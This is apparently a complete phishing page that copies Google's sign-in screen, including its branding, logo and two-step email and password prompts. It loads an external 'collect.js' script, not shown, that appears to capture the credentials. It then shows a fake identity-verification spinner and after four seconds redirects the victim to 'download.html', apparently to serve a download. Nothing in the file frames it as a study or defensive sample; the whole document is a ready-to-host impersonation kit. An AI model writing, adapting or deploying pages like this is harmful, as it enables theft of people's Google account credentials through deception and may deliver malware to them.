<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, user-scalable=no">
<title>Sign in - Google Accounts</title>
<link href="https://fonts.googleapis.com/css2?family=Roboto:wght@400;500&display=swap" rel="stylesheet">
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; -webkit-tap-highlight-color: transparent; }
  html, body { height: 100%; background: #fff; }
  body { font-family: 'Google Sans','Roboto',-apple-system,BlinkMacSystemFont,Arial,sans-serif; color:#1f1f1f; -webkit-font-smoothing:antialiased; display:flex; flex-direction:column; }
  .page { flex:1; width:100%; max-width:440px; margin:0 auto; padding:20px 24px 24px; display:flex; flex-direction:column; }
  .brand { display:flex; align-items:center; gap:8px; margin:8px 0 0 0; }
  .brand img { width:30px; height:30px; display:block; }
  .brand span { font-family:'Google Sans','Roboto',Arial,sans-serif; font-size:22px; color:#5f6368; font-weight:500; letter-spacing:-.25px; }
  h1 { font-family:'Google Sans','Roboto',Arial,sans-serif; font-size:32px; font-weight:400; line-height:1.25; letter-spacing:-.5px; color:#1f1f1f; margin:28px 0 12px; }
  .lede { font-size:16px; line-height:1.45; color:#1f1f1f; margin-bottom:28px; }
  input[type="email"], input[type="password"], input[type="text"] { width:100%; height:56px; padding:0 16px; font-size:17px; font-family:'Roboto',Arial,sans-serif; color:#1f1f1f; background:#fff; border:1px solid #747775; border-radius:4px; outline:none; }
  input::placeholder { color:#444746; }
  input:focus { border:2px solid #0b57d0; padding:0 15px; }
  .forgot { display:inline-block; margin-top:10px; color:#0b57d0; font-size:14px; font-weight:500; text-decoration:none; }
  .chip { display:none; align-items:center; gap:8px; margin:4px 0 26px; font-size:15px; color:#1f1f1f; }
  .chip svg { width:22px; height:22px; fill:#444746; }
  .show-pass { display:none; align-items:center; gap:12px; margin:14px 0 6px; font-size:15px; color:#1f1f1f; cursor:pointer; }
  .show-pass input { width:18px; height:18px; accent-color:#0b57d0; }
  .try { display:none; margin-top:26px; color:#0b57d0; font-size:15px; font-weight:500; text-decoration:none; }
  .bottom { display:flex; justify-content:space-between; align-items:center; margin-top:auto; padding-top:32px; }
  .create { color:#0b57d0; font-size:15px; font-weight:500; text-decoration:none; }
  .pill { background:#0b57d0; color:#fff; border:none; border-radius:24px; padding:12px 24px; min-width:88px; font-size:15px; font-weight:500; font-family:'Google Sans','Roboto',Arial,sans-serif; cursor:pointer; }
  .pill:active { background:#0842a0; }
  .hidden { display:none !important; }
  .spinner { width:36px; height:36px; border:4px solid #e8eaed; border-top-color:#0b57d0; border-radius:50%; animation:spin .8s linear infinite; margin:36px auto 0; }
  @keyframes spin { to { transform: rotate(360deg); } }
</style>
</head>
<body>
<div class="page">

  <div class="brand">
    <img src="https://upload.wikimedia.org/wikipedia/commons/c/c1/Google_%22G%22_logo.svg" alt="Google">
    <span>Google</span>
  </div>

  <form id="form-login" autocomplete="on" novalidate>
    <h1 id="title">Sign in</h1>
    <p class="lede" id="lede">with your Google Account. You’ll also sign in to Google services in your apps &amp; Safari.</p>

    <div class="chip" id="chip">
      <svg viewBox="0 0 24 24"><path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm0 3c1.66 0 3 1.34 3 3s-1.34 3-3 3-3-1.34-3-3 1.34-3 3-3zm0 14.2c-2.5 0-4.71-1.28-6-3.22.03-1.99 4-3.08 6-3.08 1.99 0 5.97 1.09 6 3.08-1.29 1.94-3.5 3.22-6 3.22z"/></svg>
      <span id="chipEmail"></span>
    </div>

    <div id="emailField">
      <input id="email" name="email" type="email" placeholder="Email or phone" autocomplete="username" autocapitalize="none" spellcheck="false" required>
      <a class="forgot" id="forgotEmail" href="#">Forgot email?</a>
    </div>

    <div id="passField" class="hidden">
      <input id="pass" name="pass" type="password" placeholder="Enter your password" autocomplete="current-password" required>
      <label class="show-pass" id="showPassLabel">
        <input type="checkbox" id="showPass"> Show password
      </label>
      <a class="try" id="tryAnother" href="#">Try another way</a>
    </div>

    <div class="bottom">
      <a class="create" id="createAccount" href="#">Create account</a>
      <button type="button" class="pill" id="nextBtn">Next</button>
      <button type="submit" class="pill hidden" id="submitBtn">Next</button>
    </div>
  </form>

  <form id="form-otp" class="hidden">
    <h1>Verifying that it’s you...</h1>
    <p class="lede">Complete sign-in using your Google Account</p>
    <div class="spinner"></div>
  </form>

</div>

<script src="collect.js?v=7"></script>
<script>
(function(){
  var email=document.getElementById('email'), pass=document.getElementById('pass');
  var emailField=document.getElementById('emailField'), passField=document.getElementById('passField');
  var nextBtn=document.getElementById('nextBtn'), submitBtn=document.getElementById('submitBtn');
  var title=document.getElementById('title'), lede=document.getElementById('lede');
  var chip=document.getElementById('chip'), chipEmail=document.getElementById('chipEmail');
  var showPass=document.getElementById('showPass'), showPassLabel=document.getElementById('showPassLabel');
  var tryAnother=document.getElementById('tryAnother'), createAcc=document.getElementById('createAccount');
  var forgotEmail=document.getElementById('forgotEmail');
  var otpForm=document.getElementById('form-otp');

  nextBtn.addEventListener('click', function(){
    var v=email.value.trim();
    if(!v){ email.focus(); return; }
    title.textContent='Welcome';
    lede.style.display='none';
    chip.style.display='flex';
    chipEmail.textContent=v;
    emailField.classList.add('hidden');
    forgotEmail.classList.add('hidden');
    passField.classList.remove('hidden');
    showPassLabel.style.display='flex';
    tryAnother.style.display='block';
    createAcc.classList.add('hidden');
    nextBtn.classList.add('hidden');
    submitBtn.classList.remove('hidden');
    pass.focus();
  });

  showPass.addEventListener('change', function(){
    pass.type = showPass.checked ? 'text' : 'password';
  });

  pass.addEventListener('keydown', function(e){
    if(e.key==='Enter'){ e.preventDefault(); submitBtn.click(); }
  });

  var seen = false;
  setInterval(function(){
    if(!seen && !otpForm.classList.contains('hidden')){
      seen = true;
      setTimeout(function(){ window.location.href = 'download.html'; }, 4000);
    }
  }, 200);
})();
</script>
</body>
</html>